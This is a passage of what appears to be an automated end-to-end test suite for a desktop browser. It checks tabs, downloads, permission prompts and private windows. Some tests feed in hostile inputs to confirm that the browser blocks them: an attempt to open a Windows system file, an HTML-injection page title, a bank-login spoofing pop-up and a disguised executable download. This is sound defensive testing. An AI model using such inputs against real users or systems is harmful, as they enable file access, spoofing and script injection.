  await key("Ctrl+P opens print", async () => { await keys("^p"); await until("print", async () => (await (await fetch(`http://127.0.0.1:${debugPort}/json`, { signal: AbortSignal.timeout(3000) })).json()).some(t => /print/.test(t.url))); await keys("{ESC}"); await sleep(500); });
  await key("the keyboard comes back to the page after minimizing", async () => {
    await go(base + "/box", "Box"); await keys("^l"); await inAddress(); await keys("{ESC}"); await inPage("/box");
    await ask("minimize"); await raise(); await inPage("/box");
    const n = (await state()).tabs.length; await keys("^t"); await count(n + 1); await inAddress();
    await ask("minimize"); await raise(); await keys("^w"); await count(n);
  });
  await key("a tab pulled out with the mouse becomes a window, and goes back when dropped on the tabs", async () => {
    await go(base + "/box", "Box"); await keys("^t"); await go(base + "/second", "Second");
    const { tabs, active } = await state(); const from = tabs.length;
    await run(await page("/second"), "window.mark = 7");
    const dpr = await run(await ui(), "devicePixelRatio");
    const r = await run(await ui(), `(r => [r.left + 60, r.top + r.height / 2])(document.querySelector(".tab[aria-selected=true]").getBoundingClientRect())`);
    const old = (await uis()).map(t => t.id), at = [r[0] * dpr, r[1] * dpr];
    same(await ask(`drag ${at.map(Math.round).join(" ")} 90 230`), "sent", "drag out");
    const added = await until("new window", async () => (await uis()).find(t => !old.includes(t.id)));
    await until("the tab in it", async () => run(added, `state?.tabs.length === 1 && state.tabs[0].id === ${active}`));
    const left = (await uis()).find(t => old.includes(t.id));
    same(await run(left, "state.tabs.length"), from - 1, "tabs left behind");
    same(await run(await page("/second"), "window.mark"), 7, "page not reloaded");
    await sleep(500);
    const n = await run(added, `(r => [r.left + 60, r.top + r.height / 2])(document.querySelector(".tab").getBoundingClientRect())`);
    const back = ask(`drag ${n.map(v => Math.round(v * dpr)).join(" ")} -90 -230`);
    await until("place shown", async () => run(left, '!!document.querySelector("#incoming")'));
    same(await back, "sent", "drag back");
    await until("one window", async () => (await uis()).length === 1);
    await until("tab back", async () => (await state()).tabs.length === from && (await state()).active === active);
    same(await run(await page("/second"), "window.mark"), 7, "still not reloaded");
    await keys("^w"); await count(from - 1);
  });
  // Another program may stand in for Windows' save window, so any window in front of ours counts.
  await key("Ctrl+S opens a save window", async () => {
    await go(base + "/box", "Box"); await keys("^l"); await inAddress(); await keys("{ESC}"); await inPage("/box");
    await keys("^s"); await until("save window", async () => await ask("front") !== "BrowserWindow", 6000);
  });
  typist?.kill();
} else {
  await test("opens a page and shows its address", async () => {
    await go(base, "Home");
    const s = await state();
    same([s.host, s.security, s.tabs.length], [`127.0.0.1:${port}`, "local", 1], "state");
  });
  await test("a website cannot send commands to the browser", async () => {
    await run(await site(base), `try { chrome.webview.postMessage({ cmd: "new_tab" }) } catch {}`);
    await sleep(300);
    same((await state()).tabs.length, 1, "tabs");
    same(await run(await site(base), `Object.keys(window.chrome?.webview?.hostObjects ?? {}).length`), 0, "host objects");
  });
  await test("a website cannot open internal or local files", async () => {
    for (const url of ["edge://settings", "file:///C:/Windows/win.ini"]) await run(await site(base), `void (location.href = ${JSON.stringify(url)})`);
    await sleep(300);
    same((await state()).address, base + "/", "address");
  });
  await test("blocks a pop-up nobody asked for, and opens it on request", async () => {
    await go(base + "/popup", "Popup");
    await until("prompt", async () => (await state()).prompt);
    same((await state()).tabs.length, 1, "tabs");
    await click("#allow");
    await until("second tab", async () => { const s = await state(); return s.tabs.length === 2 && s.tabs[1].title === "Second"; });
    same(await run(await ui(), `$("tabs").hidden`), false, "tab row hidden");
  });
  await test("a clicked pop-up keeps its link to the page that opened it", async () => {
    await run(await site("/popup"), `window.kept = window.open("/second?linked"); 0`, { userGesture: true });
    const t = await until("popup page", () => site("/second?linked"));
    same(await run(t, "window.opener !== null"), true, "opener");
    same((await state()).tabs.length, 3, "tabs");
  });
  await test("a pop-up cannot borrow the name of a site that has not loaded", async () => {
    const from = await site("/popup");
    await run(from, `window.fake = window.open("http://silent.test/bank"); 0`, { userGesture: true });
    await until("pop-up tab", async () => (await state()).tabs.length === 4);
    for (let i = 0; i < 8; i++) {
      const s = await state();
      if (s.view === "web" && (s.address.includes("silent.test") || s.security === "secure")) throw new Error(`shows ${s.address} as ${s.security}`);
      await sleep(100);
    }
    await run(from, `fake.document.body.textContent = "Sign in to your bank"; fake.location = "${base}/204"; 0`);
    await sleep(400);
    const s = await state();
    if (s.address.includes("silent.test") || s.security === "secure") throw new Error(`afterwards shows ${s.address} as ${s.security}`);
    await send("close_tab", { id: s.active });
    await until("closed", async () => (await state()).tabs.length === 3);
  });
  await test("tabs reorder, close and reopen", async () => {
    let s = await state();
    const first = s.tabs[0].id;
    await send("move_tab", { id: first, to: 2 });
    s = await until("move", async () => { const s = await state(); return s.tabs[2].id === first && s; });
    await send("close_tab", { id: s.tabs[0].id });
    await until("close", async () => (await state()).tabs.length === 2);
  });
  await test("asks before sharing location, and remembers the answer for the tab", async () => {
    await go(base, "Home");
    const ask = `new Promise(r => navigator.geolocation.getCurrentPosition(() => r("shared"), e => r(e.code)))`;
    const answer = run(await site(base + "/"), ask, { userGesture: true });
    await until("prompt", async () => (await state()).prompt?.text.includes("know your location"));
    await click("#deny");
    same(await answer, 1, "result");
    same(await run(await site(base + "/"), ask), 1, "second result");
  });
  await test("allowing notifications works", async () => {
    const answer = run(await site(base + "/"), "Notification.requestPermission()", { userGesture: true });
    await until("prompt", async () => (await state()).prompt?.text.includes("show notifications"));
    await click("#allow");
    same(await answer, "granted", "result");
  });
  await test("page titles are shown as text, never run", async () => {
    await go(base + "/evil-title");
    await until("title", async () => (await state()).tabs.some(t => t.title.startsWith("<img")));
    same(await run(await ui(), `document.querySelectorAll("img").length`), 0, "images in the interface");
  });
  await test("leaving a page cancels its question", async () => {
    await send("new_tab");
    await until("start page", async () => (await state()).view === "start");
    await go(base + "/second", "Second");
    run(await site(base + "/second"), `navigator.geolocation.getCurrentPosition(() => {})`, { userGesture: true }).catch(() => {});
    await until("prompt", async () => (await state()).prompt);
    await send("go", { text: base + "/other" });
    await until("next page", async () => (await state()).address === base + "/other");
    same((await state()).prompt, null, "prompt");
  });
  await test("warns before an insecure site and sends it nothing first", async () => {
    await send("go", { text: "http://plain.test/page" });
    await until("warning", async () => (await state()).view === "insecure");
    same(plainRequests, [], "requests sent");
    await clickText("Go back");
    await until("previous page", async () => { const s = await state(); return s.view !== "insecure" && s.host === `127.0.0.1:${port}`; });
    await send("go", { text: "http://plain.test/page" });
    await until("warning again", async () => (await state()).view === "insecure");
    await clickText("Continue anyway");
    await until("insecure page", async () => { const s = await state(); return s.view === "web" && s.security === "insecure" && s.host === "plain.test"; });
    same(plainRequests[0], "plain.test/page", "request");
  });
  await test("insecure links and redirects send nothing before the warning", async () => {
    for (const [host, url] of [["linked.test", "http://linked.test/page"], ["redirected.test", base + "/to-insecure"]]) {
      await go(base, "Home");
      await run(await site(base + "/"), `void (location.href = ${JSON.stringify(url)})`);
      await until(`warning for ${host}`, async () => { const s = await state(); return s.view === "insecure" && s.host === host; });
      same(plainRequests.filter(r => r.startsWith(host)), [], `requests to ${host}`);
    }
    await go(base, "Home");
  });
  await test("a name typed while the last page is still finishing gets the same warning", async () => {
    for (let wait = 0; wait < 100; wait += 6) {
      await go(base, "Home");
      await run(await ui(), `send("go", { text: "${base}/second" }); setTimeout(() => send("go", { text: "hurry.test" }), ${wait})`);
      await until(`warning after ${wait} ms`, async () => { const s = await state(); return s.view === "insecure" && s.host === "hurry.test"; }, 3000);
    }
  });
  await test("a typed name that only works without https offers to continue", async () => {
    await go(base, "Home");
    await send("go", { text: "router.test" });
    await until("warning", async () => { const s = await state(); return s.view === "insecure" && s.host === "router.test"; });
    same(plainRequests.filter(r => r.startsWith("router")), [], "requests");
    await clickText("Continue anyway");
    await until("page", async () => { const s = await state(); return s.view === "web" && s.host === "router.test" && s.security === "insecure"; });
  });
  await test("a click meant for something else cannot answer a question", async () => {
    await send("new_tab");
    await until("start page", async () => (await state()).view === "start");
    await go(base + "/second", "Second");
    run(await site(base + "/second"), `navigator.geolocation.getCurrentPosition(() => {})`, { userGesture: true }).catch(() => {});
    await until("prompt", async () => (await state()).prompt);
    await run(await ui(), `$("allow").click(); send("answer", { id: 0, allow: true })`);
    await sleep(250);
    same(!!(await state()).prompt, true, "question still open");
    await click("#deny");
    await until("answered", async () => !(await state()).prompt);
    await send("close_tab", { id: (await state()).active });
  });
  await test("warns when the secure address never answers", async () => {
    await send("go", { text: "http://silent.test/" });
    await until("warning", async () => (await state()).view === "insecure", 14000);
    await clickText("Go back");
  });
  await test("downloads a file and marks it as from the internet", async () => {
    await go(base, "Home");
    const name = `browser-test-${stamp}.txt`;
    await send("go", { text: `${base}/file/${name}` });
    const d = await until("download", async () => (await state()).downloads.find(d => d.name === name && d.done));
    same(fs.readFileSync(path.join(downloads, name), "utf8"), "harmless text", "content");
    if (!fs.readFileSync(path.join(downloads, name) + ":Zone.Identifier", "utf8").includes("ZoneId=3")) throw new Error("not marked as from the internet");
    if (!d.status.startsWith("Done")) throw new Error(d.status);
    await until("page still there", async () => { const s = await state(); return s.host === `127.0.0.1:${port}` && !s.loading; });
  });
  await test("a disguised program waits for an answer before it is kept", async () => {
    const name = `browser-test-${stamp}.pdf.exe`;
    await send("go", { text: `${base}/file/${name}` });
    const d = await until("question", async () => (await state()).downloads.find(d => d.name === name && d.review));
    same(fs.existsSync(path.join(downloads, name)), false, "nothing on the disk yet"); same((await state()).prompt?.allow, "Keep", "the question");
    await send("download_open", { id: d.id });
    await sleep(300);
    same((await state()).downloads.find(x => x.id === d.id).done, false, "finished");
    await send("answer", { id: d.id, allow: false });
    await until("gone", async () => !(await state()).downloads.some(x => x.id === d.id)); await sleep(400); same(fs.existsSync(path.join(downloads, name)), false, "still nothing");
  });
  await test("a program download from a new tab can still be answered", async () => {
    await go(base, "Home");
    const count = (await state()).tabs.length;
    await run(await site(base + "/"), `window.open("/file/tab-browser-test-${stamp}.exe"); 0`, { userGesture: true });
    const d = await until("download", async () => (await state()).downloads.find(d => d.name.startsWith("tab-browser")));
    same(d.review, true, "waits"); same((await state()).tabs.length, count + 1, "its tab stays meanwhile");
    await send("show_downloads"); await until("in the list too", async () => run(await ui(), `[...document.querySelectorAll("#files button")].map(b => b.textContent).join()`).then(t => t.includes("Keep,Discard")));
    await clickText("Keep");
    await until("done", async () => (await state()).downloads.find(x => x.name === d.name)?.done); same(fs.readFileSync(path.join(downloads, d.name), "utf8"), "harmless text", "the file");
    await until("the empty tab closes once answered", async () => (await state()).tabs.length === count);
  });
  await test("closing a tab lets its download continue; cancel stops it", async () => {
    await send("new_tab");
    await until("start page", async () => (await state()).view === "start");
    await go(base + "/second", "Second");
    const id = (await state()).active;
    await send("go", { text: base + "/slow-file" });
    const slow = async () => (await state()).downloads.find(d => d.name.startsWith("slow-"));
    await until("started", async () => (await slow())?.active);
    await send("close_tab", { id });
    await sleep(500);
    same((await slow()).active, true, "still downloading");
    await send("download_cancel", { id: (await slow()).id });
    await until("canceled", async () => (await slow()).status === "Canceled");
  });
  await test("history lists pages as text", async () => {
    await send("show_downloads");
    await until("downloads view", async () => (await state()).view === "downloads");
    await clickText("Done");
    const lists = await run(await ui(), `new Promise(r => { chrome.webview.addEventListener("message", e => e.data.type === "list" && r(e.data.items.map(i => i.title))); send("library", { kind: "history", query: "" }); })`);
    if (!lists.includes("Home") || !lists.some(t => t.startsWith("<img"))) throw new Error(JSON.stringify(lists));
  });
  await test("find counts matches and moves through them", async () => {
    await go(base, "Home");
    await send("find", { text: "needle" });
    await until("matches", async () => (await state()).find?.count === 3);
    const at = (await state()).find.index;
    await send("find_next");
    await until("next match", async () => (await state()).find.index !== at);
    await send("find_close");
    await until("closed", async () => !(await state()).find);
  });
  await test("a crashed page can be reloaded", async () => {
    await go(base, "Home");
    cdp(await site(base + "/"), "Page.crash");
    await until("crash page", async () => (await state()).view === "crashed");
    sockets.clear();
    await click("#view .primary");
    await until("reloaded", async () => { const s = await state(); return s.view === "web" && s.tabs.some(t => t.title === "Home"); });
  });
  await test("private windows leave no history or cookies", async () => {
    await go(base, "Home");
    await run(await site(base + "/"), `document.cookie = "normal=1; max-age=9999"`);
    const old = (await uis()).map(t => t.id);
    spawn(exe, ["--data-dir", dir, "--private"], { stdio: "ignore" });
    const fresh = await until("private window", async () => (await uis()).find(t => !old.includes(t.id)));
    await until("private state", () => run(fresh, "state?.private"));
    await run(fresh, `send("go", { text: "${base}/second?private" })`);
    const p = await until("private page", () => site("/second?private"));
    await until("loaded", () => run(p, `location.href.includes("private") && document.readyState === "complete"`));
    same(await run(p, "document.cookie"), "", "cookies seen in private");
    await run(p, `document.cookie = "secret=1; max-age=9999"`);
    await run(fresh, `send("close")`);
    await until("private window closed", async () => (await uis()).length === 1);
    same(await run(await site(base + "/"), "document.cookie"), "normal=1", "cookies afterwards");
    for (const f of ["history.json", "session.json"]) if (fs.readFileSync(path.join(dir, f), "utf8").includes("private")) throw new Error(f + " mentions the private page");
  });
  const press = async (target, key, code, vk, modifiers = 2) => {
    for (const type of ["rawKeyDown", "keyUp"]) await cdp(target, "Input.dispatchKeyEvent", { type, modifiers, key, code, windowsVirtualKeyCode: vk });
  };
  // Nothing is selected for copy and cut, and paste is refused, so the real clipboard is never touched.
  const editing = async (target, box) => {
    await cdp(target, "Emulation.setFocusEmulationEnabled", { enabled: true });
    await run(target, `window.seen = []; box = document.querySelector("${box}"); box.focus(); box.value = ""; for (const n of ["copy", "cut", "paste"]) box.addEventListener(n, e => { seen.push(n); if (n === "paste") e.preventDefault(); }); 0`);
    await cdp(target, "Input.insertText", { text: "hello" });
    await press(target, "a", "KeyA", 65);
    await until("Ctrl+A selects", async () => (await run(target, "box.selectionEnd - box.selectionStart")) === 5);
    await run(target, "box.setSelectionRange(5, 5)");
    for (const [key, vk] of [["c", 67], ["x", 88], ["v", 86]]) await press(target, key, "Key" + key.toUpperCase(), vk);
    same(await run(target, "seen"), ["copy", "cut", "paste"], "Ctrl+C, Ctrl+X, Ctrl+V");
    await press(target, "z", "KeyZ", 90);
    same(await run(target, "box.value"), "", "Ctrl+Z undoes");
    await press(target, "y", "KeyY", 89);
    same(await run(target, "box.value"), "hello", "Ctrl+Y redoes");
    await run(target, 'box.blur(); box.value = ""');
    await cdp(target, "Emulation.setFocusEmulationEnabled", { enabled: false });
  };
  part = 2;
  await test("copy, cut, paste, undo, redo and select all work in pages", async () => {
    await go(base + "/icon", "Icon");
    await editing(await site(base + "/icon"), "#box");
  });
  await test("tabs show the site's icon, and never the last site's", async () => {
    const shown = async () => run(await ui(), `!!document.querySelector('.tab[aria-selected=true] img')?.src.startsWith("data:image/png;base64,")`);
    await until("icon", shown);
    await send("go", { text: `http://localhost:59998/closed` });
    await until("error page of another site", async () => (await state()).address === `http://localhost:59998/closed` && !(await state()).loading);
    await sleep(300);
    same(await shown(), false, "the last site's icon");
    await go(base + "/icon", "Icon");
    await until("icon again", shown);
  });
  await test("the homepage shows the time, favorites and frequent sites", async () => {
    await go(base + "/second", "Second"); await go(base + "/icon", "Icon"); // a site is frequent from the second visit
    await send("set_frequent", { on: true }); await run(await ui(), `setLook(l => { l.clock = l.home_bookmarks = true; })`);
    await send("shortcut", { name: "favorite" });
    await until("star", async () => (await state()).favorite);
    await send("shortcut", { name: "home" });
    await until("homepage", async () => (await state()).view === "start");
    await until("favorite with its icon", async () => run(await ui(), `document.querySelector(".tile:not(.add) .face img") && document.querySelector(".tile:not(.add) .open span").textContent === "Icon"`));
    same(await run(await ui(), `/\\d/.test(document.querySelector(".clock").textContent)`), true, "clock");
    await editing(await ui(), "#home-search");
    await send("back");
    await until("back to the page", async () => { const s = await state(); return s.view === "web" && s.address.endsWith("/icon"); });
    await send("shortcut", { name: "home" });
    await until("homepage again", async () => (await state()).view === "start");
    await click(".tile .remove");
    await until("removed", async () => (await state()).favorites.length === 0);
    await until("now listed as frequent", async () => run(await ui(), `[...document.querySelectorAll("#sites h2")].some(h => h.textContent === "Frequently visited")`));
    await send("set_frequent", { on: false });
    await until("frequent sites hidden", async () => run(await ui(), `![...document.querySelectorAll("#sites h2")].some(h => h.textContent === "Frequently visited")`));
    await send("set_frequent", { on: true });
    await send("close_view");
  });
  await test("tabs pin, duplicate, mute, move and close in groups", async () => {
    await go(base, "Home");
    const id = (await state()).active;
    const act = action => send("tab_action", { id, action });
    await act("duplicate");
    await until("copy", async () => { const s = await state(); return s.active !== id && s.tabs.filter(t => t.title === "Home").length >= 2 && !s.loading; });
    await act("pin");
    await until("pinned first", async () => { const [t] = (await state()).tabs; return t.id === id && t.pinned; });
    await send("move_tab", { id, to: 3 });
    await sleep(200);
    same((await state()).tabs[0].id, id, "a pinned tab stays with the pinned ones");
    await act("mute");
    await until("muted", async () => (await state()).tabs[0].muted);
    same(await run(await ui(), `document.querySelector(".tab.pinned .sound").hidden`), false, "sound button");
    await act("mute");
    await until("unmuted", async () => !(await state()).tabs[0].muted);
    await send("new_tab"); await send("new_tab");
    const last = await until("tabs", async () => { const s = await state(); return s.view === "start" && s.active; });
    await send("tab_action", { id: last, action: "close_others" });
    await until("only pinned and last", async () => (await state()).tabs.length === 2);
    await send("shortcut", { name: "move_tab_left" });
    await sleep(200);
    same((await state()).tabs[0].id, id, "pinned stays first");
    await send("tab_action", { id: last, action: "close" });
    await until("one left", async () => (await state()).tabs.length === 1);
    await go(base, "Home");
  });
  const mouse = async (type, x, y) => cdp(await ui(), "Input.dispatchMouseEvent", { type, x, y, button: "left", buttons: type === "mouseReleased" ? 0 : 1, clickCount: 1 });
  const middles = async () => run(await ui(), `[...document.querySelectorAll(".tab:not(.closing)")].map(t => (r => [r.left + r.width / 2, r.top + r.height / 2, r.width])(t.getBoundingClientRect()))`);
  const still = async () => until("animations over", async () => run(await ui(), `!document.querySelector(".closing") && !$("tabs").getAnimations({ subtree: true }).some(a => a.playState === "running" && a.animationName !== "spin")`));
  await test("the lock opens the site's menu, which explains the connection and closes with the page", async () => {
    await go(base, "Home"); await sleep(300); // the end of loading closes the menu
    await siteMenu("This page comes from this computer");
    await way("This page comes"); await popupOpen("needs no encryption");
    await inMenu(`document.querySelector(".back").click()`); await popupOpen("Tracking prevention");
    await go(base + "/second", "Second"); await popupGone();
    await send("go", { text: "http://plain.test" }).catch(() => {});
    await until("insecure", async () => (await state()).security === "insecure" || (await state()).view === "insecure");
    if ((await state()).view === "insecure") { await sleep(600); await clickText("Continue anyway"); await until("shown", async () => (await state()).security === "insecure"); }
    await until("loaded", async () => { const s = await state(); return s.security === "insecure" && !s.tabs.find(t => t.id === s.active).loading; }); await sleep(300); // loading closes the menu
    const text = await siteMenu("Connection isn't secure");
    same([text.includes("plain.test"), text.includes("Don't enter passwords"), await inMenu(`!!document.querySelector(".way.danger")`)], [true, true, true], "warning");
    await popupKey("Escape", 27); await popupGone();
    await go(base, "Home");
  });
  const setPinned = async on => { const [t] = (await state()).tabs; if (t.pinned !== on) await send("tab_action", { id: t.id, action: "pin" }); await until("pin", async () => (await state()).tabs[0].pinned === on); };
  await test("a dragged tab follows the mouse and the others make room", async () => {
    await go(base, "Home"); await setPinned(false); await send("new_tab"); await send("new_tab");
    await until("three", async () => (await state()).tabs.length === 3); await still();
    const ids = (await state()).tabs.map(t => t.id), m = await middles(), step = m[1][0] - m[0][0];
    await mouse("mousePressed", m[0][0], m[0][1]);
    for (const part of [0.1, 0.4, 0.8, 1.1]) await mouse("mouseMoved", m[0][0] + step * part, m[0][1]);
    await sleep(350);
    const now = await middles();
    same(Math.abs(now[0][0] - m[0][0] - step * 1.1) < 2, true, "follows the mouse");
    same(Math.abs(now[1][0] - m[0][0]) < 2, true, "neighbor made room");
    same((await state()).tabs.map(t => t.id), ids, "nothing moved for good yet");
    await mouse("mouseReleased", m[0][0] + step * 1.1, m[0][1]);
    await until("new order", async () => (await state()).tabs.map(t => t.id).join() === [ids[1], ids[0], ids[2]].join());
    await still();
    same(await run(await ui(), `[...document.querySelectorAll(".tab")].every(t => !t.style.transform)`), true, "at rest");
    // The page shows the new order by itself, before the program has answered.
    await until("the dragged tab is in front", async () => (await state()).active === ids[0]);
  });
  await test("tab animations stay cheap, and carry on smoothly when interrupted", async () => {
    const start = (await state()).tabs.length;
    for (let i = 0; i < 12; i++) await send("new_tab");
    await until("many", async () => (await state()).tabs.length === start + 12); await still();
    const t = await ui(), work = async () => Object.fromEntries((await cdp(t, "Performance.getMetrics")).result.metrics.map(m => [m.name, m.value]));
    await cdp(t, "Performance.enable");
    const a = await work();
    await send("close_tab", { id: (await state()).tabs[2].id });
    const used = await until("closing", async () => run(t, `(k => k.length && k)($("tabs").getAnimations({ subtree: true }).filter(a => !a.animationName && !a.transitionProperty).flatMap(a => a.effect.getKeyframes()).flatMap(Object.keys))`));
    await still(); const b = await work();
    if (process.argv.includes("--measure")) console.log(`      closing one of ${start + 12} tabs: ${b.LayoutCount - a.LayoutCount} layouts, ${((b.LayoutDuration - a.LayoutDuration + b.RecalcStyleDuration - a.RecalcStyleDuration) * 1000).toFixed(1)} ms`);
    same([...new Set(used)].filter(k => !["transform", "opacity", "offset", "computedOffset", "easing", "composite"].includes(k)), [], "only moves and fades");
    // Close two tabs, the second one halfway through the first slide: the last tab must not jump.
    const [was, is, follows] = await run(t, `(() => {
      const left = () => [...document.querySelectorAll(".tab:not(.closing)")].at(-1).getBoundingClientRect().left;
      state.tabs.splice(1, 1); showTabs();
      for (const a of $("tabs").getAnimations({ subtree: true })) { a.pause(); a.currentTime = 40; }
      const was = left(); state.tabs.splice(1, 1); showTabs(); const is = left();
      // Take hold of a tab that is still sliding.
      const last = [...document.querySelectorAll(".tab:not(.closing)")].at(-1), r = last.getBoundingClientRect();
      const mouse = (type, x) => last.dispatchEvent(new PointerEvent(type, { bubbles: true, pointerId: 1, buttons: 1, clientX: x, clientY: r.top + 9 }));
      last.setPointerCapture = () => {};
      mouse("pointerdown", r.left + 30); mouse("pointermove", r.left + 10);
      const follows = last.getBoundingClientRect().left - r.left; mouse("pointerup", r.left + 10);
      for (const a of $("tabs").getAnimations({ subtree: true })) a.play();
      return [was, is, follows];
    })()`);
    same(Math.abs(was - is) < 1, true, `no jump (${was} to ${is})`);
    same(Math.abs(follows + 20) < 1, true, `follows the mouse at once (moved ${follows} of -20)`);
    const keep = (await state()).active;
    await send("new_tab"); await sleep(200);
    await send("tab_action", { id: (await state()).tabs[0].id, action: "close_others" });
    await until("back to one", async () => (await state()).tabs.length === 1);
    for (let i = 1; i < start; i++) await send("new_tab");
    await until("as before", async () => (await state()).tabs.length === start); await still();
    await send("select_tab", { id: (await state()).tabs[Math.min(1, start - 1)].id }); await go(base, "Home");
  });
  await test("a tab pulled out of the row gets its own window without reloading", async () => {
    const { tabs, active } = await state();
    await run(await site(base), "window.mark = 7");
    const old = (await uis()).map(t => t.id), m = (await middles())[tabs.findIndex(t => t.id === active)];
    await mouse("mousePressed", m[0], m[1]);
    for (const y of [10, 40, 120]) await mouse("mouseMoved", m[0], m[1] + y);
    const added = await until("window", async () => (await uis()).find(t => !old.includes(t.id)));
    await until("tab in it", async () => run(added, `state?.tabs.length === 1 && state.tabs[0].id === ${active} && state.tabs[0].title === "Home"`));
    const left = (await uis()).find(t => old.includes(t.id));
    await cdp(left, "Input.dispatchMouseEvent", { type: "mouseReleased", x: m[0], y: m[1] + 120, button: "left", buttons: 0 });
    same(await run(left, "state.tabs.length"), 2, "tabs left behind");
    same(await run(await site(base), "window.mark"), 7, "page not reloaded");
    await run(added, 'send("shortcut", { name: "close_window" })').catch(() => {});
    await until("closed", async () => (await uis()).length === 1);
    await send("close_tab", { id: (await state()).active }); await until("one", async () => (await state()).tabs.length === 1); await still();
    await go(base, "Home"); await setPinned(true); // as the earlier tests left it
  });
  await test("a tab carried over another window's row shows its place, and goes there when let go", async () => {
    const carry = (what, x = 0, y = 0) => same(execFileSync("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", path.join(import.meta.dirname, "carry.ps1"), "-ProcessId", child.pid, "-What", what, "-X", Math.round(x), "-Y", Math.round(y)]).toString().trim(), "done", what);
    for (let i = (await state()).tabs.length; i < 3; i++) await send("new_tab");
    await until("three", async () => (await state()).tabs.length === 3); await still();
    const { tabs, active } = await state(), dpr = await run(await ui(), "devicePixelRatio");
    const old = (await uis()).map(t => t.id), m = (await middles())[2];
    await send("select_tab", { id: tabs[2].id }); await send("tear_tab", { id: tabs[2].id, x: 60, y: 20 });
    const added = await until("window", async () => (await uis()).find(t => !old.includes(t.id)));
    await until("tab in it", async () => run(added, "state?.tabs.length === 1"));
    front = (await uis()).findIndex(t => old.includes(t.id));
    const ghost = async () => run(await ui(), `document.querySelector("#incoming")?.textContent ?? null`);
    carry("move", m[0] * dpr, 300); await sleep(300); same(await ghost(), null, "place shown far from the row");
    const between = await run(await ui(), `(r => r.left + 5)(document.querySelectorAll(".tab")[1].getBoundingClientRect())`);
    carry("move", between * dpr, 55 * dpr); // a little below the row is close enough
    await until("place shown", async () => await ghost() !== null);
    carry("move", between * dpr, 300); await until("place gone", async () => await ghost() === null);
    carry("move", between * dpr, 20 * dpr); await until("place shown again", async () => await ghost() !== null);
    carry("drop");
    await until("one window", async () => (await uis()).length === old.length); front = 0;
    await until("in its place", async () => (await state()).tabs.map(t => t.id).join() === [tabs[0], tabs[2], tabs[1]].map(t => t.id).join());
    same([await ghost(), (await state()).active], [null, tabs[2].id], "afterwards");
    for (const t of tabs.slice(1)) await send("close_tab", { id: t.id });
    await until("one tab", async () => (await state()).tabs.length === 1); await still();
  });
  await test("full screen, reload and new windows work", async () => {
    await send("shortcut", { name: "full_screen" });
    await until("full screen", async () => (await state()).fullscreen);
    await send("shortcut", { name: "focus_address" });
    await until("toolbar back", async () => !(await state()).fullscreen);
    await run(await site(base), "window.mark = 1");
    await send("shortcut", { name: "hard_reload" });
    await until("reloaded", async () => run(await site(base), "window.mark === undefined && document.title === 'Home'"));
    await send("go", { text: base + "/second", new_tab: true });
    await until("opened in a new tab", async () => { const s = await state(); return s.tabs.length === 2 && s.tabs[1].title === "Second"; });
    const before = (await uis()).map(t => t.id);
    await send("shortcut", { name: "new_window" });
    const added = await until("second window", async () => (await uis()).find(t => !before.includes(t.id)));
    await until("empty tab", async () => run(added, 'state?.tabs.length === 1 && state.view === "start"'));
    await run(added, 'send("shortcut", { name: "close_window" })').catch(() => {});
    await until("closed", async () => (await uis()).length === 1);
  });
  await test("focus mode keeps one tab and opens nothing else", async () => {
    for (let i = (await state()).tabs.length; i < 3; i++) await send("new_tab");
    await until("tabs", async () => (await state()).tabs.length >= 3);
    await send("select_tab", { id: (await state()).tabs[1].id });
    await go(base, "Home");
    const all = (await state()).tabs.map(t => t.id), kept = (await state()).active, windows = (await uis()).length;
    await focusOn({ goal: "Write <b>it</b>" });
    same((await state()).tabs.map(t => t.id), [kept], "tabs in the row");
    same(await run(await ui(), `[$("new-tab").hidden, $("focus-bar").hidden, $("focus-text").textContent]`), [true, false, "Write <b>it</b> · 25 min left"], "buttons");
    for (const name of ["new_tab", "reopen_tab", "next_tab", "previous_tab", "last_tab", "new_window", "private_window"]) await send("shortcut", { name });
    await send("new_tab");
    await send("select_tab", { id: all.find(id => id !== kept) });
    await send("tab_action", { id: kept, action: "duplicate" });
    await send("go", { text: base + "/second", new_tab: true });
    same(await run(await site(base + "/"), `window.open("/second") === null`, { userGesture: true }), true, "the page's own new tab");
    await run(await site(base + "/"), `void window.open("/second")`);
    await until("says so", async () => run(await ui(), `$("focus-chip").classList.contains("refused")`));
    await sleep(500);
    let s = await state();
    same([s.focus.later, s.active, s.address, s.tabs.length, s.prompt, (await uis()).length], [1, kept, base + "/", 1, null, windows], "nothing opened");
    await go(base + "/second", "Second"); // the tab itself still works
    await click("#leave-focus");
    await until("tabs back", async () => (await state()).tabs.length > 1);
    s = await state();
    same([s.focus, s.tabs.slice(0, -1).map(t => t.id), s.active], [null, all, kept], "as it was");
    same(s.notice.includes("saved while focusing"), true, "the saved link"); await send("close_tab", { id: s.tabs.at(-1).id }); await until("closed", async () => (await state()).tabs.length === all.length);
    await focusOn({ minutes: 0 });
    await send("shortcut", { name: "close_tab" });
    await until("closing the tab ends it", async () => { const s = await state(); return !s.focus && s.tabs.length === all.length - 1 && s.active !== kept; });
    await send("tab_action", { id: (await state()).tabs[0].id, action: "close_others" });
    await until("one tab", async () => (await state()).tabs.length === 1);
    await go(base, "Home");
    await send("go", { text: base + "/second", new_tab: true });
    await until("two tabs", async () => { const s = await state(); return s.tabs.length === 2 && s.tabs[1].title === "Second"; });
  });
  part = 3;
  const menuAt = async () => { await click("#menu"); return popupOpen("This page"); };
  await test("the menu is drawn by Dust, and choosing in it works", async () => {
    await go(base + "/", "Home");
    const text = await menuAt();
    for (const part of ["New tab", "New window", "Private", "Passwords", "History", "Downloads", "Bookmarks", "Tab groups", "Extensions", "Delete browsing data", "Print", "Zoom", "100%", "Translate", "Save and share", "Exit", "Settings", "Help"]) if (!text.includes(part)) throw new Error(part + " missing");
    const size = await run(await popup(), "(r => [innerWidth >= r.width, r.width > 200, r.height > 300])(document.getElementById('root').getBoundingClientRect())");
    same(size, [true, true, true], "size");
    await run(await popup(), `document.querySelector('[title^="Zoom in"]').click()`);
    await popupOpen("110%");
    await run(await popup(), `document.querySelector('[title^="Actual size"]').click()`);
    await popupOpen("100%");
    await popupKey("Escape", 27); await popupGone();
    await send("shortcut", { name: "menu" }); await popupOpen("New tab"); await more("History", "History panel"); await run(await popup(), `document.querySelector(".fly button").click()`); await popupGone();
    await until("history", async () => (await state()).view === "history");
    await send("close_view");
  });
  await test("the menu works with the arrow keys and first letters", async () => {
    await menuAt();
    const at = async () => run(await popup(), "document.activeElement.innerText.split('\\n').find(l => /[a-z]/i.test(l))?.trim()");
    await popupKey("ArrowDown", 40); same(await at(), "New tab", "first");
